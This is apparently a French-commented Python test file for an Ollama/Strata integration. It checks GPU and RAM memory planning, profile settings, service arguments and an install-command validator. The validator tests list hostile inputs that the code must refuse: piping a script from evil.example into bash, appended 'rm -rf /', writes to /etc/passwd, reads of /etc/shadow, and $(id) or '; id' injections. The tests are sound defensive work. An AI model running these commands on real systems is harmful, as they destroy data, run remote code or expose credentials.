#!/usr/bin/env python3
"""Strata d'abord : plan mémoire (Radeon RX 7800 XT 16 Go + 16 Go de RAM et autres cas), réglages du profil, arguments du service,
fichiers écrits par la console, commande d'installation (forme officielle comprise), scripts des tâches (compte « strata »),
et strata-serve.sh avec un faux programme strata."""
import os, subprocess, sys, tempfile
sys.dont_write_bytecode = True
LIB = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src", "rootfs", "usr", "local", "lib", "ollamabuntu")
sys.path.insert(0, LIB)
import strata as S
n = 0
def ok(c, m):
    global n; n += 1; print(("[%02d] OK   - " if c else "[%02d] ÉCHEC - ") % n + m, flush=True)
    if not c: sys.exit(1)
def refuses(f, *a):
    try: f(*a); return False
    except ValueError: return True

# ------------------------------------------------------------------ plan mémoire : la machine cible
HW = S.HW_PRESETS["rx7800xt-16"]
p = S.plan(HW["vram_mib"], HW["ram_mib"], {})
x = p["experts"]
ok(p["model"] == "qwen36-q4" and p["name"] == "qwen3.6:35b-a3b", "16/16, réglages par défaut : Qwen3.6-35B-A3B UD-Q4_K_XL, présenté sous « qwen3.6:35b-a3b »")
# Mesuré sur la machine cible (RX 7800 XT 16 Go + 15 Go de RAM) : le moteur ignore resident-budget-gib et garde une copie de tous les experts en
# mémoire système ; le chargement reste bloqué. Le plan doit le dire au lieu de promettre un débit.
ok(p["mode"] == "short" and p["verdict"] == "bad" and "Non viable" in p["verdict_text"], "16/16 : « non viable » (copie de tous les experts en mémoire système impossible), plan déconseillé")
ok(p["ram"]["short"] > 0 and abs(x["ram"] - x["total"]) < 0.02 and x["disk"] == 0, "16/16 : il manque de la mémoire système, dit en Gio ; aucune part « lue sur le disque » n'est promise")
vsum = sum(q["gib"] for q in p["vram"]["parts"]) + p["vram"]["free"]
ok(abs(vsum - p["vram"]["total"]) < 0.05, "mémoire vidéo : la somme des parties égale la carte (%.2f / %.2f Gio)" % (vsum, p["vram"]["total"]))
keys = [q["key"] for q in p["ram"]["parts"]]
ok(keys == ["system", "strata", "webui", "ollama", "experts", "headroom"], "mémoire système : système, Strata, Open WebUI, annexe Ollama, experts, marge (pas de lecteur d'images par défaut)")
ok(p["settings"]["budget"] is None and "kv" not in p["settings"], "aucun budget d'experts ni format de cache imposé (le moteur Qwen3.6 les ignore)")

# machine à 32 Go : la copie de tous les experts tient
m32 = S.plan(HW["vram_mib"], 32768, {})
ok(m32["mode"] == "resident" and m32["verdict"] == "ok" and m32["ram"]["short"] == 0 and abs(m32["experts"]["ram"] - m32["experts"]["total"]) < 0.02,
   "16 Go de mémoire vidéo + 32 Go de RAM : viable, copie de tous les experts en mémoire système")
rsum = sum(q["gib"] for q in m32["ram"]["parts"]) + m32["ram"]["free"]
ok(abs(rsum - m32["ram"]["total"]) < 0.05, "mémoire système (32 Go) : la somme des parties égale la mémoire présente")
ok(m32["experts"]["vram_pct"] >= 45, "32 Go de RAM : environ la moitié des experts sur la carte (%d %%)" % m32["experts"]["vram_pct"])

# variantes (machine à 32 Go)
p2 = S.plan(HW["vram_mib"], 32768, {"parallel": 2})
ok(p2["verdict"] == "warn" and p2["experts"]["vram"] < m32["experts"]["vram"], "2 requêtes à 32K : moins de place aux experts, plan seulement « possible »")
p3 = S.plan(HW["vram_mib"], 32768, {"parallel": 2, "ctx": 16384})
ok(p3["verdict"] == "ok", "2 requêtes à 16K : recommandé (alternative pour plusieurs applications)")
ok(S.plan(HW["vram_mib"], 32768, {"model": "qwen36-q8"})["verdict"] == "bad", "Q8_0 sur 16 Go + 32 Go : non viable (copie de 31,9 Gio d'experts)")
big = S.plan(24576, 65536, {})
ok(big["mode"] == "resident" and big["experts"]["disk"] == 0, "24 Go + 64 Go : copie de tous les experts en mémoire système (mode « resident »)")
ok(S.plan(49152, 65536, {})["mode"] == "gpu", "48 Go de mémoire vidéo : tout le modèle sur la carte")
ok(S.plan(49152, 8192, {})["mode"] == "gpu", "tout sur la carte : la mémoire système ne limite plus")
ok(S.plan(6144, 16384, {})["mode"] == "none" and S.plan(0, 16384, {})["mode"] == "none", "carte de 6 Go ou aucune carte : impossible, dit clairement")
ok(S.plan(16368, 8192, {})["verdict"] == "bad", "16 Go de mémoire vidéo mais 8 Go de RAM : déconseillé")

# ------------------------------------------------------------------ réglages du profil
ok(S.profile_clean({"ctx": "65536", "parallel": "2", "headroom": "2,5"})["headroom"] == 2.5, "réglages : nombres saisis acceptés (virgule décimale)")
for bad in ({"ctx": 12345}, {"parallel": 9}, {"vision": "gpu"}, {"model": "inconnu"}, {"name": "a b"}, {"headroom": 0.5}, {"ollama_cap": 20}):
    ok(refuses(S.profile_clean, bad), "réglage refusé : %r" % bad)
ok(S.profile_clean({})["think"] == "off" and S.engine_entry({})["think"] == "off", "raisonnement désactivé par défaut : les remplaçants de modèles sans raisonnement restent courts")
ok(S.engine_entry({"think": ""})["think"] == "" and refuses(S.profile_clean, {"think": "on"}), "raisonnement : « selon le modèle » accepté, autre valeur refusée")
ok(S.served_name(S.profile_clean({"name": "qwen3:default"})) == "qwen3:default", "nom présenté aux applications personnalisable")

# ------------------------------------------------------------------ arguments du service et fichiers écrits
a = S.launch_args({}, m32)
ok(a[:5] == ["launch", "--family", "qwen36", "--model", "ud-q4_k_xl"] and a[a.index("--port") + 1] == str(S.BACKEND_PORT) and a[a.index("--access") + 1] == "local",
   "lancement : famille et taille du modèle, port interne, accès local seulement")
ok("--no-tui" in a and "--yes" in a and "--restart" in a and a[a.index("--context") + 1] == "32768" and a[a.index("--parallel") + 1] == "1", "lancement : sans écran, sans question, relance si les réglages changent ; contexte et requêtes du plan")
ok("STRATA_RESIDENT_HEADROOM_GIB=3" in a and "--kv" not in a and "resident-budget-gib=" not in " ".join(a), "lancement : marge transmise au moteur ; ni --kv int8 ni budget d'experts (ignorés par le moteur Qwen3.6)")
ok(all(S.TOKEN_RE.match(t) for t in a), "chaque argument est un mot sans espace ni caractère du shell")
env = S.env_text({}, m32)
ok('STRATA_ARGS="launch --family qwen36' in env and "STRATA_PORT=%d" % S.BACKEND_PORT in env and "mode resident" in env, "strata.env : arguments du service, port et résumé du plan")
oe = S.ollama_env_text()
ok("ROCR_VISIBLE_DEVICES=-1" in oe and "HIP_VISIBLE_DEVICES=-1" in oe and "OLLAMA_MAX_LOADED_MODELS=1" in oe, "annexe Ollama : processeur seulement, un modèle à la fois")
di = S.ollama_dropin_text({"ollama_cap": 2.5})
ok("MemoryMax=2560M" in di and "MemoryHigh" not in di and S.OLLAMA_ENV in di, "plafond d'Ollama : MemoryMax (pas MemoryHigh, qui ralentirait le cache de pages)")
e = S.engine_entry({"ctx": 16384})
ok(e["source"] == "strata" and e["port"] == S.ENGINE_PORT and e["backend_port"] == S.BACKEND_PORT and e["idle_min"] == 0 and e["boot"] is True and e["ctx"] == 16384,
   "entrée de la table des moteurs : source « strata », jamais arrêté pour inactivité, démarré avec le serveur")
sys.path.insert(0, LIB)
import llamacpp as L
ok(L.config_clean(e)["source"] == "strata", "l'entrée passe la validation des moteurs (ports dans leurs plages)")

# ------------------------------------------------------------------ commande d'installation
official = S.install_clean(S.OFFICIAL_INSTALL)
ok(official.startswith("curl -fsSL --connect-timeout 15 --max-time 120 'https://github.com/Niko1221/Strata/") and official.endswith("-o install.sh && sh install.sh"),
   "forme officielle du README (-o install.sh && sh install.sh) acceptée")
good = "curl -fsSL https://github.com/Niko1221/Strata/releases/latest/download/install.sh | bash"
c = S.install_clean(good)
ok(c.startswith("curl -fsSL 'https://github.com/Niko1221/Strata/") and c.endswith("| bash"), "forme « | bash » acceptée, adresse mise entre guillemets")
ok(S.install_clean("") == "", "commande vide : non renseignée")
ok(S.install_clean("wget -qO- https://raw.githubusercontent.com/Niko1221/Strata/main/install.sh | sh") != "", "wget accepté")
for bad in ("curl https://evil.example/x.sh | bash", "curl https://github.com/other/Strata/x.sh | bash", good + "; rm -rf /", good + " && id", good + " > /etc/passwd",
            "curl 'https://github.com/Niko1221/Strata/$(id)' | bash", "curl https://github.com/Niko1221/Strata/x.sh | bash -c 'id'", "rm -rf /", "bash -c 'curl x'",
            "curl https://github.com/Niko1221/Strata/x.sh -o a.sh && sh b.sh", "curl https://github.com/Niko1221/Strata/x.sh -o /etc/x && sh /etc/x",
            "curl https://github.com/Niko1221/Strata/x.sh -o a.sh && sh a.sh && id", "curl https://github.com/Niko1221/Strata/x.sh | sudo sh",
            "curl --config /etc/shadow https://github.com/Niko1221/Strata/x.sh | sh"):
    ok(refuses(S.install_clean, bad), "refusée : " + bad[:70])

# ------------------------------------------------------------------ scripts des tâches
ok(S.bench_clean("http://127.0.0.1:8080/", "qwen4", 3) == ("http://127.0.0.1:8080", "qwen4", 3), "mesure : adresse locale et modèle acceptés")
ok(S.bench_clean("http://localhost:11700", "a", 99)[2] == 6 and S.bench_clean("http://localhost:11700", "a", 1)[2] == 2, "nombre d'essais borné (2 à 6)")
for url, model in (("http://10.0.0.5:8080", "m"), ("https://127.0.0.1:8080", "m"), ("http://127.0.0.1:8080/x", "m"), ("http://127.0.0.1:8080", "m'; id"), ("http://127.0.0.1:8080", "")):
    ok(refuses(S.bench_clean, url, model), "mesure refusée : %s %r" % (url, model))
for kind in ("check", "bench", "install", "plan", "launch", "status", "stop", "prepare"):
    sc = S.script(kind, good, "http://127.0.0.1:%d" % S.BACKEND_PORT, "qwen3.6:35b-a3b", 3, "", {}, p)
    ok(subprocess.run(["bash", "-n"], input=sc.encode()).returncode == 0, "script « %s » : syntaxe shell valide" % kind)
ins = S.script("install", S.OFFICIAL_INSTALL)
ok("exec runuser -u strata --" in ins and "HOME=/var/lib/ollamabuntu/strata/home" in ins and ins.index("runuser") < ins.index("curl"), "installation : exécutée par le compte « strata » (jamais root), son dossier personnel défini avant la commande")
ok("install.sh && sh install.sh" in ins, "installation : la commande officielle est passée telle quelle")
pre = S.script("prepare", "", "", "", 3, "", {}, p)
ok("strata launch --plan --family qwen36" in pre and "strata launch --family qwen36" in pre and "--no-tui --yes --restart" in pre and pre.rstrip().count("strata launch --stop") == 1 and "runuser -u strata" in pre,
   "préparation : plan, premier lancement avec le plan mémoire (téléchargement), puis arrêt, sous le compte « strata »")
ok(refuses(S.script, "prepare"), "préparation sans profil refusée")
ok(S.args_clean("  --family qwen  --model Qwen3.6-35B-A3B ") == "--family qwen --model Qwen3.6-35B-A3B", "options de lancement manuel normalisées")
for bad in ("--model x; id", "--model $(id)", "--stop", "--model x | sh", "a" * 201):
    ok(refuses(S.args_clean, bad), "options refusées : " + bad[:30])
la = S.script("launch", "", "", "", 3, "--family qwen36")
ok("strata launch --no-tui --port %d --access local --family qwen36" % S.BACKEND_PORT in la and "launch --stop" in S.script("stop"), "lancement manuel : port interne et accès local imposés")
ok(refuses(S.script, "install", "", "", ""), "installation sans commande refusée")
ok(refuses(S.script, "inconnue"), "tâche inconnue refusée")
ok(subprocess.run(["bash", "-n", os.path.join(LIB, "strata-phase0.sh")]).returncode == 0, "strata-phase0.sh : syntaxe valide")

# ------------------------------------------------------------------ strata-serve.sh avec un faux programme strata
tmp = tempfile.mkdtemp(); home = os.path.join(tmp, "home"); os.makedirs(os.path.join(home, ".local", "bin"))
fake = os.path.join(home, ".local", "bin", "strata"); out = os.path.join(tmp, "argv")
open(fake, "w").write("#!/bin/sh\nprintf '%%s\\n' \"$@\" > %s\n" % out); os.chmod(fake, 0o755)
SERVE = os.path.join(LIB, "strata-serve.sh")
def serve(action, args):
    return subprocess.run(["bash", SERVE, action], env={"HOME": home, "STRATA_ARGS": args, "PATH": "/usr/bin:/bin"}, capture_output=True, text=True)
r = serve("start", " ".join(a))
ok(r.returncode == 0 and open(out).read().split("\n")[:-1] == a, "service : « start » passe exactement les arguments du profil à strata")
r = serve("stop", "")
ok(r.returncode == 0 and open(out).read().split() == ["launch", "--stop"], "service : « stop » arrête Strata (launch --stop)")
for bad in ("", "serve --x", "launch --model $(id)", "launch --model a;id", "launch --stop", "launch --open"):
    os.path.exists(out) and os.remove(out)
    r = serve("start", bad)
    ok(r.returncode != 0 and not os.path.exists(out), "service : arguments refusés sans rien lancer : %r" % bad)
os.remove(fake)
r = serve("start", " ".join(a))
ok(r.returncode != 0 and "pas installé" in r.stderr, "service : Strata absent -> message clair")
# Régression : Strata refuse un dossier de modèles sous /var/lib hors du home du compte ; le dossier doit rester sous HOME_DIR
ok(S.DATA_DIR.startswith(S.HOME_DIR + "/"), "dossier des modèles sous le home du compte « strata » (sinon Strata : « is a system folder »)")
print("OK")
